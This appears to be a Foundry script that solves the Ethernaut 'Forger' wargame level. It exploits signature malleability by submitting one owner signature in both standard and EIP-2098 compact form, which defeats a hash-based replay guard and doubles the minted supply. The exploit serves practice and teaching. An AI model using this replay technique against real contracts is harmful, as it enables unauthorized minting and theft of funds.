// SPDX-License-Identifier: MIT

pragma solidity ^0.8.30;

import { Script } from "forge-std/Script.sol";
import { Forger } from "../src/Forger.sol";
import { SignatureMalleability } from "../exploit/SignatureMalleability.sol";

/// @title ForgerSolverScript — on-chain solver for the Ethernaut "Forger" level
/// @notice Redeems the pre-signed owner signature TWICE against a deployed instance:
/// once in its standard 65-byte (r,s,v) form, once in its 64-byte EIP-2098 compact form.
/// Both recover to `owner` over the same message but have different keccak256, so the
/// `signatureUsed[keccak256(sig)]` guard accepts both -> totalSupply reaches 200 ether.
///
/// Env: INSTANCE_ADDRESS (the Forger instance). The signer comes from the CLI wallet
/// flags (`--account`), so no private key is read here.
///
/// Run (Foundry keystore account "TestAccount"):
///   forge script script/ForgerSolverScript.s.sol --rpc-url $RPC_URL \
///     --account TestAccount --broadcast --gas-estimate-multiplier 500 --start-fresh
///
/// The high multiplier is required because Foundry under-estimates gas vs live Sepolia
/// (each mint needs ~362k on-chain); `--start-fresh` avoids resuming a prior failed run.
contract ForgerSolverScript is Script {
    using SignatureMalleability for bytes;

    Forger public forger;

    bytes signature = hex"f73465952465d0595f1042ccf549a9726db4479af99c27fcf826cd59c3ea7809402f4f4be134566025f4db9d4889f73ecb535672730bb98833dafb48cc0825fb1c";
    uint256 amount = 100 ether;
    address receiver = 0x1D96F2f6BeF1202E4Ce1Ff6Dad0c2CB002861d3e;
    bytes32 salt = 0x044852b2a670ade5407e78fb2863c51de9fcb96542a07186fe3aeda6bb8a116d;
    uint256 deadline = 115792089237316195423570985008687907853269984665640564039457584007913129639935;

    function run() public {

        address instance = vm.envAddress("INSTANCE_ADDRESS");

        vm.startBroadcast();

        forger = Forger(instance);

        forger.createNewTokensFromOwnerSignature(
            signature,
            receiver,
            amount,
            salt,
            deadline
        );

        forger.createNewTokensFromOwnerSignature(
            signature.toCompact(),
            receiver,
            amount,
            salt,
            deadline
        );

        vm.stopBroadcast();

    }
}